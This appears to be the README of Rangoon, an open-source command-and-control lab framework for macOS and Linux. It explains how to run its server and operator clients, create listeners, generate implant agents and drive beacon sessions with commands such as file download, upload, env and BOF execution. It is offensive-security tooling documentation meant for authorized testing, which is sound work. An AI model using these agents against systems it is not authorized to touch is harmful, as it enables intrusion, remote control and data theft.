# Rangoon

Rangoon is a macOS/Linux command-and-control lab framework for systems you own
or have explicit permission to test.

It includes:

- a Go server with an embedded operator console
- a desktop operator UI
- a CLI operator client
- generated macOS/Linux agents
- a simple macOS/Linux BOF SDK
- example WASM, Mach-O, and BOF modules
- an optional Mythic payload-type integration

## Safety and scope

Use Rangoon only in an authorized lab or on machines you control. Do not commit
runtime state, generated payloads, logs, downloaded files, or private
certificates.

Runtime/generated paths such as `server-state/`, `out/`, `downloads/`, `logs/`,
`.mythic-build/`, UI build output, and compiled module artifacts are ignored by
Git.

## Requirements

- Go matching the version in `go.mod`
- Node.js/npm, only needed for the desktop UI
- macOS or Linux test machines
- optional: Mythic, Docker, and the Mythic `http` C2 profile for Mythic testing
- optional: osxcross for full macOS native payload builds from Linux

## Quick start from GitHub

First-time users should start here:

[docs/GETTING_STARTED.md](docs/GETTING_STARTED.md)

Clone and verify:

```sh
git clone https://github.com/mug33nn/Rangoon.git
cd Rangoon
go mod download
go test ./...
```

Start a local server with the embedded console:

```sh
go run ./cmd/rangoon-server
```

For a LAN lab, start the server with an operator API for the UI:

```sh
go run ./cmd/rangoon-server \
  -addr 0.0.0.0:8443 \
  -api-addr 0.0.0.0:9443 \
  -listener-url https://192.168.0.206:8443 \
  -operator-password 'change-this-password' \
  -tls-hosts localhost,127.0.0.1,192.168.0.206 \
  -rotate-tls
```

Replace `192.168.0.206` with your Rangoon server IP.

## Build and run the desktop UI

```sh
cd rangoon-ui/frontend
npm install
npm run build

cd ..
go build -tags "desktop,production" \
  -ldflags "-s -w -extldflags '-framework UniformTypeIdentifiers'" \
  -o build/bin/rangoon-ui .

./build/bin/rangoon-ui
```

Connect with:

- API URL: `https://127.0.0.1:9443` or `https://YOUR_SERVER_IP:9443`
- CA cert: `../server-state/server.crt`
- password: the value from `-operator-password`
- client name: `rangoon-ui`

The UI remembers the last successful API URL.

## CLI operator client

Local token/state auth:

```sh
go run ./cmd/rangoon-client \
  -url https://127.0.0.1:9443 \
  -state server-state
```

Password auth from another machine:

```sh
go run ./cmd/rangoon-client \
  -url https://YOUR_SERVER_IP:9443 \
  -ca server-state/server.crt \
  -password 'change-this-password' \
  -name client-a
```

## Create a listener

From the Rangoon console or CLI client:

```text
rangoon> listener add lab-https --type=https-beacon --bind=0.0.0.0:8443 --url=https://YOUR_SERVER_IP:8443
rangoon> listeners
```

`--bind` is where the Rangoon server listens.
`--url` is what generated agents connect to.

Common listener types:

- `https-beacon`
- `https-mtls-beacon`
- `websocket-tls`
- `quic`
- `tcp-beacon`

## Generate a lab agent

macOS Apple Silicon:

```text
rangoon> generate --listener=lab-https --os=darwin --arch=arm64 --sleep=30 --jitter=20
```

If the Rangoon server is running on Linux and needs to build full macOS
payloads with BOF/Mach-O/dylib/wasm/rinject support, install a Darwin
cross-toolchain such as osxcross and start/package Rangoon with:

```bash
export RANGOON_OSXCROSS_ROOT=/opt/osxcross
```

For basic macOS payloads without those native runners, set
`RANGOON_ALLOW_DARWIN_NO_CGO=1`.

First-time Linux/osxcross setup is documented in:

```text
docs/DARWIN_CROSS_COMPILE.md
```

Linux amd64:

```text
rangoon> generate --listener=lab-https --os=linux --arch=amd64 --sleep=30 --jitter=20
```

Linux arm64:

```text
rangoon> generate --listener=lab-https --os=linux --arch=arm64 --sleep=30 --jitter=20
```

Generated payloads are written to `out/`.

Payload formats:

- macOS: Mach-O executable
- Linux: ELF executable

Run the generated agent on your lab host. A session should appear in the UI or
console.

## Basic session usage

```text
rangoon> sessions
rangoon> interact 1
beacon> help
beacon> info
beacon> pwd
beacon> ls
beacon> whoami
beacon> ps
beacon> env
beacon> sleep 30 20
beacon> back
```

`sleep 30 20` means a 30-second sleep with 20% jitter.

## File usage

```text
beacon> read /etc/hosts
beacon> download /tmp/test.txt
beacon> upload /local/path/test.txt /tmp/test.txt
beacon> rm /tmp/test.txt
```

## BOF, WASM, and native modules

BOF SDK and examples:

```text
bof/README.md
```

Direct BOF run:

```text
beacon> bof /absolute/path/to/bof/macos/sample.o hello
beacon> bof /absolute/path/to/bof/linux/sample.o hello
```

UI module manifests:

```text
bof/macos/sample.json
bof/linux/sample.json
bof/macos/ranbelt/ranbelt.json
bof/linux/ranpeas/ranpeas.json
wasm_script/hello.json
macho_script/macho_test.json
```

Load them from:

```text
Modules -> Script Manager -> Load
```

Run only modules that match the session OS and architecture.

## UI playbooks

Playbooks are local UI command lists for simple repeatable checks.

Open:

```text
Modules -> Playbooks
```

Workflow:

1. Select a session.
2. Open `Modules -> Playbooks`.
3. Click `New`.
4. Add commands and optional arguments.
5. Choose `Stop playbook` or `Skip error and go next`.
6. Set an optional delay between commands.
7. Save, select the playbook, and click `Run`.

The command picker includes built-in commands and imported BOF, Mach-O, dylib,
and WASM module commands. Playbook output appears in the normal Beacon terminal.

## Mythic integration

Mythic support is optional and separate from normal Rangoon mode.

- Normal Rangoon payloads connect to the Rangoon server.
- Mythic-built payloads use `transport=mythic-http` and connect to Mythic.

See:

```text
docs/MYTHIC_USAGE.md
docs/DARWIN_CROSS_COMPILE.md
```

Package the Mythic payload type:

```sh
./integrations/mythic/package_payload_type.sh
```

## Full usage guide

For first-time setup and detailed normal Rangoon usage, see:

- [docs/GETTING_STARTED.md](docs/GETTING_STARTED.md)
- [docs/USAGE.md](docs/USAGE.md)
